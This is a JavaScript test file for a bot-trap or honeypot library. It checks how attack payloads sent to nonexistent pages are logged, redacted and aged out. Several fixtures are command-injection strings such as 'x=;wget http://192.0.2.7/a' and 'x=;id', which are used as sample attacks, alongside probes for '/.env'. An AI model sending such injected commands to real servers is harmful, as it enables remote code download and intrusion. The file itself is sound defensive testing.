// What bots send where no trap catches them goes into the vault too, and nothing in the
// answer of the site says so.
import { test } from "node:test";
import assert from "node:assert/strict";
import { forget, labyrinthMiss, withLabyrinth } from "../../src/index.js";
import { drawPayloads, dropOldPayloads, forgetPayloads, groupPayloads, keepPayload, missedQuery, PAYLOADS, readPayloads } from "../../src/payloads.js";
import { VAULT, dropOld, forgetVault, sentOf } from "../../src/vault.js";
import { d1, vaultFor } from "./vault-world.mjs";

const KEY = "k3y9f2ab77c1d04e5f6a8b9c0d1e2f3a4";
const kv = (sites) => ({ get: async (name) => (name === "labyrinth/sites" ? { v: 1, sites } : null), put: async () => {} });
async function world({ sites = null, ...more } = {}) {
  forget();
  forgetPayloads();
  const vault = await vaultFor();
  const misses = [];
  const hits = [];
  const env = { LABYRINTH_VAULT: vault.binding, LABYRINTH_DB: d1(), LABYRINTH_MISS_AE: { writeDataPoint: (r) => misses.push(r) }, LABYRINTH_AE: { writeDataPoint: (r) => hits.push(r) }, LABYRINTH_DELAY_MS: "1", LABYRINTH_MIN_DELAY_MS: "1", LABYRINTH_MAX_DELAY_MS: "1", ...(sites ? { LABYRINTH_KV: kv(sites) } : {}), ...more };
  return { vault, env, misses, hits };
}
const asked = (path, { body, headers = {}, method, host = "shop.example" } = {}) =>
  new Request(`https://${host}${path}`, { method: method || (body === undefined ? "GET" : "POST"), body, headers: { "cf-connecting-ip": "203.0.113.9", "user-agent": "curl/8", ...(body === undefined ? {} : { "content-length": String(Buffer.byteLength(body)) }), ...headers } });
async function visit(request, env, site = () => new Response("not here", { status: 404, headers: { "x-own": "1" } })) {
  const jobs = [];
  const res = await withLabyrinth({ fetch: async (r) => site(r) }).fetch(request, env, { waitUntil: (work) => jobs.push(work) });
  const out = { status: res.status, headers: [...res.headers], text: await res.text() };
  for (let i = 0; i < jobs.length; i++) await jobs[i];
  return out;
}

test("an attack sent to a page that is not there is kept whole, and the vault can show it", async () => {
  const { vault, env, misses } = await world();
  const res = await visit(asked("/no/such/page", { body: "x=;wget http://192.0.2.7/a&password=hunter-2-Blue" }), env);
  assert.deepEqual(res, { status: 404, headers: [["content-type", "text/plain;charset=UTF-8"], ["x-own", "1"]], text: "not here" }, "the site's own answer, untouched");
  const [row] = await vault.raw();
  assert.match(row.text, /^POST \/no\/such\/page[^]*password=hunter-2-Blue$/);
  assert.ok(row.hot);
  const [copy] = await readPayloads(env);
  assert.equal(copy.hot, 1);
  assert.doesNotMatch(JSON.stringify(copy), /hunter-2/);
  assert.equal(misses.length, 1);
  assert.equal(misses[0].doubles[2], copy.id, "the record says which one it sent");
});

test("anything else on a real site is locked for its owner alone, unless the site is shown in full", async () => {
  const body = "name=Jane&message=Hello";
  for (const [sites, hot] of [[null, false], [[{ host: "shop.example", name: "Shop", showAll: true }], true]]) {
    const { vault, env } = await world({ sites });
    await visit(asked("/contact-us-old", { body, headers: { "content-type": "application/x-www-form-urlencoded" } }), env);
    const [row] = await vault.raw();
    assert.match(row.text, /message=Hello/);
    assert.equal(row.hot, hot);
    const [copy] = await readPayloads(env);
    assert.equal(copy.hot, 0);
    assert.equal(Boolean(copy.read), hot);
    assert.doesNotMatch(JSON.stringify(copy), /Jane|Hello/);
  }
});

test("somebody at the address of one that was caught is not taken for it", async () => {
  const { vault, env } = await world();
  await visit(asked("/.env"), env);
  await visit(asked("/no/such/page", { body: "hello=1" }), env);
  await visit(asked("/no/such/page", { body: "x=;wget http://192.0.2.7/a" }), env);
  const hot = new Map((await vault.raw()).map((row) => [row.text.split("\n").at(-1), row.hot]));
  assert.deepEqual([...hot].sort(), [["hello=1", false], ["x=;wget http://192.0.2.7/a", true]]);
});

test("a flood of what no trap caught takes no room from what the traps catch, here and on the dashboard", async () => {
  const { vault, env } = await world();
  const { bytes } = VAULT;
  const day = 86400;
  const now = Math.floor(Date.now() / 1000);
  const db = vault.env.LABYRINTH_VAULT_DB.db;
  const put = (path, body, at) => keepPayload(env, asked(path, { body }), { sent: sentOf(new TextEncoder().encode(body), body.length, "POST"), attack: true, bait: path === "/goform/x", missed: path !== "/goform/x" }, at * 1000);
  try {
    await put("/goform/x", "x=;wget http://192.0.2.7/old", now - 10 * day);
    for (let i = 0; i < 6; i++) await put("/no/such/page", `x=;wget http://192.0.2.7/${"abcdef"[i]}`, now - 6 * day + i * 60);
    assert.equal((await vault.raw()).length, 7);
    VAULT.bytes = db.prepare("SELECT sum(size) AS n FROM rows").get().n - 1;
    await dropOld(vault.env, now + 1);
    const texts = (await vault.raw()).map((row) => row.text.split("/").at(-1));
    assert.deepEqual(texts.sort(), ["b", "c", "d", "e", "f", "old"], "the oldest that no trap caught went, though another is older");
    // The dashboard hears of it with the next one that is sent.
    forgetVault();
    await put("/no/such/page", "x=;wget http://192.0.2.7/g", now + 60);
    const kept = env.LABYRINTH_DB.db.prepare("SELECT id FROM payloads ORDER BY id").all().map((r) => r.id);
    assert.deepEqual(kept, db.prepare("SELECT id FROM rows ORDER BY id").all().map((r) => r.id));
    // With no room at all for them, only those go.
    VAULT.bytes = db.prepare("SELECT size FROM rows WHERE endless < 2").get().size;
    await dropOld(vault.env, now + 2 * day);
    assert.deepEqual((await vault.raw()).map((row) => row.text.split("/").at(-1)), ["old"]);
  } finally {
    VAULT.bytes = bytes;
  }
});

test("the dashboard's own copies go in the same order", async () => {
  const { env } = await world();
  const { bytes } = PAYLOADS;
  await visit(asked("/goform/x", { body: "x=;wget http://192.0.2.7/a" }), env);
  await visit(asked("/no/such/page", { body: "x=;wget http://192.0.2.7/b" }), env);
  const db = env.LABYRINTH_DB.db;
  try {
    db.exec("UPDATE payloads SET last = last - 86400 WHERE endless < 2");
    PAYLOADS.bytes = db.prepare("SELECT max(length(copy) + 150) AS n FROM payloads").get().n;
    await dropOldPayloads(env, { now: Date.UTC(new Date().getUTCFullYear(), new Date().getUTCMonth(), new Date().getUTCDate(), 3) });
    assert.deepEqual(db.prepare("SELECT endless FROM payloads").all().map((r) => r.endless), [0]);
  } finally {
    PAYLOADS.bytes = bytes;
  }
});

test("one that no trap caught counts with the others once a trap catches it, and never the other way", async () => {
  const { vault, env } = await world();
  const kinds = () => [vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT endless FROM rows").all(), env.LABYRINTH_DB.db.prepare("SELECT endless FROM payloads").all()].flat().map((r) => r.endless);
  const now = Date.now();
  const body = "x=;wget http://192.0.2.7/a";
  const put = (missed) => keepPayload(env, asked("/goform/x", { body }), { sent: sentOf(new TextEncoder().encode(body), body.length, "POST"), attack: true, missed }, now);
  await put(true);
  assert.deepEqual(kinds(), [2, 2]);
  await put(false);
  assert.deepEqual(kinds(), [0, 0]);
  await put(true);
  assert.deepEqual(kinds(), [0, 0]);
});

test("a copy that cannot be made costs the page nothing", async () => {
  const { env } = await world();
  const broken = asked("/no/such/page", { body: "hello=1" });
  broken.clone = () => {
    throw new Error("no");
  };
  assert.equal((await visit(broken, env)).text, "not here");
});

test("a long key in an address counts, after a question mark too, at a trap and where there is none", async () => {
  const { vault, env, misses, hits } = await world();
  await visit(asked(`/no/such/page?token=${KEY}`), env);
  await visit(asked(`/.env?token=${KEY}`), env);
  const rows = await vault.raw();
  assert.equal(rows.length, 2);
  assert.ok(rows.every((row) => row.text.includes(KEY)));
  assert.ok(misses[0].doubles[2] > 0 && hits[0].doubles[19] > 0);
  assert.doesNotMatch(JSON.stringify([misses, hits, await readPayloads(env)]), new RegExp(KEY));
  // A plain address has nothing in it, nor has a link that somebody followed from elsewhere.
  for (const path of ["/no/such/page", "/no/such/page?page=2&sort=name", `/no/such/page?fbclid=${KEY}&utm_source=x`]) await visit(asked(path), env);
  assert.equal((await vault.raw()).length, 2);
  assert.equal(misses.length, 4, "each is a miss as before");
  assert.deepEqual(misses.slice(1).map((r) => r.doubles[2]), [0, 0, 0]);
});

test("on a made-up host everything is kept, and can be shown", async () => {
  const { vault, env } = await world({ LABYRINTH_COMPANY_HOSTS: "made.example" });
  await visit(asked("/no/such/page?page=2", { host: "made.example" }), env);
  await visit(asked("/no/such/other", { host: "made.example", body: "name=Alice" }), env);
  assert.deepEqual((await vault.raw()).map((row) => row.hot), [true, true]);
});

test("a page that is there and does not take what was sent leaves no miss, only the payload", async () => {
  const { vault, env, misses } = await world();
  const shut = () => new Response("no", { status: 405 });
  const res = await visit(asked("/", { body: "x=;wget http://192.0.2.7/a" }), env, shut);
  assert.deepEqual([res.status, res.text], [405, "no"]);
  assert.equal((await vault.raw()).length, 1);
  assert.equal(misses[0].blobs[12], "shut");
  await visit(asked("/", { method: "PUT" }), env, shut);
  assert.equal(misses.length, 1);
});

test("what the site takes itself, what a service signed and what is too long is never read", async () => {
  const { vault, env, misses } = await world();
  let read = 0;
  const watched = (request) => {
    const clone = request.clone.bind(request);
    request.clone = () => {
      const copy = clone();
      const reader = copy.body.getReader.bind(copy.body);
      copy.body.getReader = () => (read++, reader());
      return copy;
    };
    return request;
  };
  const got = await visit(watched(asked("/checkout", { body: "card=1" })), env, async (r) => new Response(await r.text()));
  assert.equal(got.text, "card=1", "the site gets all of it");
  assert.equal(read, 0);
  const never = (request) => Object.assign(request, { clone: () => assert.fail("copied") });
  await visit(never(asked("/hook", { body: "a=1", headers: { "stripe-signature": "t=1" } })), env);
  await visit(never(asked("/up", { body: "a".repeat(65537) })), env);
  await visit(never(asked("/x", { body: "a=1" })), { ...env, LABYRINTH_VAULT: undefined });
  await visit(never(asked("/x", { body: "a=1" })), { ...env, LABYRINTH_SENT: "off" });
  assert.equal((await vault.raw()).length, 0);
  assert.equal(misses.length, 4, "a miss is a miss");
});

test("at the day's most there is the miss and no more, and a trap still has all its room", async () => {
  const { vault, env, misses } = await world();
  const most = VAULT.perDay[2];
  VAULT.perDay[2] = 2;
  try {
    for (let i = 0; i < 4; i++) await visit(asked("/no/such/page", { body: `note=${"abcd"[i]}` }), env);
    assert.equal((await vault.raw()).length, 2);
    assert.equal(misses.length, 4);
    await visit(asked("/goform/x", { body: "x=;wget http://192.0.2.7/a" }), env);
    assert.equal((await vault.raw()).length, 3);
  } finally {
    VAULT.perDay[2] = most;
  }
  assert.equal(PAYLOADS.perDay[2], most);
});

test("a vault that is gone costs nothing: the site answers, and the miss is written down", async () => {
  const { env, misses } = await world();
  const res = await visit(asked("/no/such/page", { body: "x=;wget http://192.0.2.7/a" }), { ...env, LABYRINTH_VAULT: { fetch: async () => Promise.reject(new Error("gone")) }, LABYRINTH_DB: { prepare: () => { throw new Error("gone"); }, batch: async () => { throw new Error("gone"); } } });
  assert.equal(res.text, "not here");
  assert.equal(misses.length, 1);
  assert.equal(misses[0].doubles[2], 0);
});

test("a site that calls the trap by hand gives it ctx for this, and without it nothing changes", async () => {
  const { vault, env, misses } = await world();
  const jobs = [];
  labyrinthMiss(asked("/no/such/page", { body: "x=;id" }), env);
  assert.equal(misses.length, 1);
  labyrinthMiss(asked("/no/such/page", { body: "x=;id" }), env, { waitUntil: (work) => jobs.push(work) });
  for (let i = 0; i < jobs.length; i++) await jobs[i];
  assert.equal((await vault.raw()).length, 1);
  assert.equal(misses.length, 2);
});

test("the page says that no trap caught it, and who sent it", async () => {
  const { env } = await world();
  await visit(asked("/no/such/page", { body: "x=;wget http://192.0.2.7/a" }), env);
  const rows = await readPayloads(env);
  const senders = [{ id: rows[0].id, ip: "203.0.113.9", n: 3, missed: 3, first: 1, last: 2 }];
  const html = drawPayloads(groupPayloads(rows, senders), { bot: "/lab/bot" });
  assert.match(html, /No trap caught it, and it got the answer of the site itself/);
  assert.match(html, /203\.0\.113\.9/);
  assert.match(drawPayloads(groupPayloads(rows, [...senders, { id: rows[0].id, ip: "203.0.113.10", n: 1, ms: 9000, first: 1, last: 2 }])), /3 of 4 times no trap caught it/);
  assert.match(missedQuery({}), /FROM labyrinth_misses .*double3 > 0/);
  assert.equal((await readPayloads(env, { missed: false })).length, 0, "nothing is looked up for these");
});
